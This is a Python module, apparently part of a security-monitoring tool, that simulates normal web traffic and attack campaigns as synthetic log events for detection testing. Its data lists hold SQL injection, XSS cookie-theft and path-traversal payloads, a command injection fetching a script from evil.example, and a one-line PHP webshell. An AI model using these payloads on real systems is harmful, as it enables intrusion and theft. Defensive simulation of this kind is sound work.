from __future__ import annotations

import random
import threading
import time
from dataclasses import dataclass

from .config import settings
from .models import Event

BENIGN_PATHS = ["/", "/products", "/pricing", "/docs", "/blog/ai-security",
                "/api/health", "/assets/app.css", "/images/hero.png", "/checkout",
                "/api/orders", "/about", "/contact"]

BENIGN_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) "
    "Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
]

ATTACKER_AGENTS = [
    "sqlmap/1.8.3#stable (https://sqlmap.org)",
    "Nikto/2.5.0",
    "masscan/1.3",
    "python-requests/2.31.0",
    "curl/8.4.0",
    "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)",
    "Go-http-client/1.1",
    "zgrab/0.x",
]

RECON_PATHS = ["/admin", "/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/",
               "/api/keys", "/server-status", "/actuator/env", "/backup/db.sql",
               "/config.json", "/.aws/credentials", "/console", "/cgi-bin/luci"]

SQLI_PAYLOADS = [
    "/search?q=1%27%20OR%201=1--",
    "/product?id=1%20UNION%20SELECT%20username,password%20FROM%20users",
    "/login?user=admin%27--&pass=x",
    "/api/item?id=1;WAITFOR%20DELAY%20'0:0:5'--",
    "/report?name=1%27%20AND%20(SELECT%20SLEEP(5))--",
]

XSS_PAYLOADS = [
    "/comment?text=<script>document.location='http://evil.example/'+document.cookie</script>",
    "/search?q=<img%20src=x%20onerror=alert(1)>",
]

TRAVERSAL_PATHS = [
    "/download?file=../../../../etc/passwd",
    "/static/..%2f..%2f..%2fetc/shadow",
]

CMD_PAYLOADS = [
    "/api/ping?host=127.0.0.1;cat%20/etc/passwd",
    "/cgi-bin/test?cmd=wget%20http://evil.example/x.sh",
]

WEBSHELL_BODY = "<?php system($_GET['c']); ?>"

FILE_TARGETS = ["/finance/Q3-report.docx", "/finance/invoices-2026.xlsx",
                "/hr/payroll.xlsx", "/shared/contracts.pdf", "/backup/customers.sql",
                "/finance/bank-export.csv", "/legal/case-files.zip"]

SCENARIOS = ["recon", "bruteforce", "sqli", "ddos", "c2", "exfil", "ransomware",
             "webshell", "credential_stuffing", "mixed"]

ATTACKER_POOL = {
    "recon": ["198.51.100.23", "198.51.100.77"],
    "bruteforce": ["203.0.113.41", "203.0.113.99"],
    "sqli": ["203.0.113.15"],
    "ddos": ["198.51.100.140", "198.51.100.141", "198.51.100.142"],
    "c2": ["192.0.2.66"],
    "exfil": ["192.0.2.88"],
    "ransomware": ["192.0.2.201"],
    "webshell": ["203.0.113.210"],
    "credential_stuffing": ["198.51.100.201"],
}


@dataclass
class Campaign:
    scenario: str
    ticks_left: int
    intensity: float
    rng: random.Random


class Simulator:
    """Menghasilkan telemetri sintetis (lalu lintas normal + kampanye serangan)."""

    def __init__(self, store) -> None:
        self.store = store
        self._lock = threading.Lock()
        self._campaigns: list[Campaign] = []
        self._thread: threading.Thread | None = None
        self._stop = threading.Event()
        self._rng = random.Random(2026)
        self._tick = 0
        self._benign_ips = [f"10.20.{i // 200}.{i % 200 + 10}" for i in range(40)]
        self._emitted = 0

    # --------------------------------------------------------------- lifecycle
    def start_thread(self) -> None:
        if self._thread and self._thread.is_alive():
            return
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, name="sentinel-simulator",
                                        daemon=True)
        self._thread.start()

    def stop_thread(self) -> None:
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=3)

    def launch(self, scenario: str, intensity: float = 1.0, duration_seconds: int = 60) -> dict:
        scenario = scenario if scenario in SCENARIOS else "mixed"
        ticks = max(1, int(duration_seconds / max(0.2, settings.simulator_interval)))
        with self._lock:
            self._campaigns.append(Campaign(scenario, ticks, max(0.2, intensity),
                                            random.Random(self._rng.randint(0, 10**6))))
            self._campaigns = self._campaigns[-6:]
        return {"scenario": scenario, "ticks": ticks, "intensity": intensity}

    def stop_all(self) -> None:
        with self._lock:
            self._campaigns.clear()

    def status(self) -> dict:
        with self._lock:
            return {
                "running": bool(self._thread and self._thread.is_alive()),
                "emitted": self._emitted,
                "campaigns": [{"scenario": c.scenario, "ticks_left": c.ticks_left}
                              for c in self._campaigns],
            }

    # ------------------------------------------------------------------- loop
    def _run(self) -> None:
        while not self._stop.is_set():
            try:
                self.tick()
            except Exception:
                pass
            self._stop.wait(settings.simulator_interval)

    def tick(self) -> None:
        self._tick += 1
        for _ in range(self._rng.randint(1, 3)):
            self._emit(self._benign_event())

        if self._tick % 9 == 0:
            with self._lock:
                idle = not self._campaigns
            if idle:
                self.launch(self._rng.choice(SCENARIOS[:-1]), intensity=1.0,
                            duration_seconds=30)

        with self._lock:
            active = list(self._campaigns)

        for campaign in active:
            self._emit_campaign(campaign)

        with self._lock:
            remaining = []
            for campaign in self._campaigns:
                campaign.ticks_left -= 1
                if campaign.ticks_left > 0:
                    remaining.append(campaign)
            self._campaigns = remaining

    def _emit(self, event: Event) -> None:
        self.store.ingest(event)
        self._emitted += 1

    def _benign_event(self) -> Event:
        path = self._rng.choice(BENIGN_PATHS)
        return Event(
            ip=self._rng.choice(self._benign_ips),
            method="POST" if path in ("/checkout", "/api/orders", "/contact") else "GET",
            path=path,
            status=self._rng.choice([200, 200, 200, 200, 304, 404]),
            bytes_out=self._rng.randint(200, 40_000),
            user_agent=self._rng.choice(BENIGN_AGENTS),
            country="ID",
            service="web",
            source="simulator",
        )

    def _emit_campaign(self, campaign: Campaign) -> None:
        scenario = campaign.scenario
        if scenario == "mixed":
            scenario = campaign.rng.choice(SCENARIOS[:-1])
        if scenario == "c2" and self._tick % 4 != 0:
            return
        count = max(1, int(round(campaign.intensity)))
        for _ in range(count):
            event = self._scenario_event(scenario, campaign.rng)
            if event:
                self._emit(event)

    def _scenario_event(self, scenario: str, rng: random.Random) -> Event | None:
        ip = rng.choice(ATTACKER_POOL.get(scenario, ["203.0.113.200"]))
        agent = rng.choice(ATTACKER_AGENTS)

        if scenario == "recon":
            return Event(ip=ip, method="GET", path=rng.choice(RECON_PATHS),
                         status=rng.choice([404, 404, 403, 200]), bytes_out=rng.randint(80, 900),
                         user_agent=agent, country="NL", source="simulator")
        if scenario == "bruteforce":
            return Event(ip=ip, method="POST", path="/login",
                         status=rng.choice([401, 401, 401, 200]),
                         bytes_out=rng.randint(100, 400), bytes_in=rng.randint(60, 140),
                         user_agent=agent, user=rng.choice(["root", "admin", "administrator"]),
                         country="RU", service="auth", source="simulator")
        if scenario == "credential_stuffing":
            return Event(ip=ip, method="POST", path="/api/login",
                         status=401, bytes_out=rng.randint(100, 300),
                         bytes_in=rng.randint(60, 200), user_agent=agent,
                         user=f"user{rng.randint(1, 5000)}@example.com", country="BR",
                         service="auth", source="simulator")
        if scenario == "sqli":
            payload = rng.choice(SQLI_PAYLOADS + XSS_PAYLOADS + TRAVERSAL_PATHS + CMD_PAYLOADS)
            return Event(ip=ip, method="GET", path=payload,
                         status=rng.choice([500, 500, 403, 200]), bytes_out=rng.randint(200, 2000),
                         user_agent=agent, country="CN", source="simulator")
        if scenario == "ddos":
            return Event(ip=ip, method="GET", path=rng.choice(["/", "/api/health", "/search"]),
                         status=rng.choice([200, 200, 503, 429]),
                         bytes_out=rng.randint(100, 800), user_agent=agent,
                         country="VN", source="simulator")
        if scenario == "c2":
            return Event(ip=ip, method="GET", path="/api/ping",
                         status=200, bytes_out=rng.randint(90, 120), bytes_in=rng.randint(20, 40),
                         user_agent=ATTACKER_AGENTS[-2], country="SG", source="simulator")
        if scenario == "exfil":
            return Event(ip=ip, method="POST", path="/api/export/customers",
                         status=200, bytes_out=rng.randint(2_500_000, 4_000_000),
                         bytes_in=rng.randint(200, 800), user_agent=ATTACKER_AGENTS[-3],
                         country="HK", source="simulator")
        if scenario == "ransomware":
            return Event(ip=ip, method="PUT", path=rng.choice(FILE_TARGETS),
                         status=200, bytes_in=rng.randint(1_000_000, 9_000_000),
                         bytes_out=rng.randint(0, 300), user_agent="AnAV-agent/1.0",
                         country="ID", service="file", source="simulator")
        if scenario == "webshell":
            return Event(ip=ip, method="POST", path="/uploads/shell.php",
                         status=200, bytes_in=len(WEBSHELL_BODY), bytes_out=180,
                         user_agent=agent, body=WEBSHELL_BODY, country="IR",
                         source="simulator")
        return None
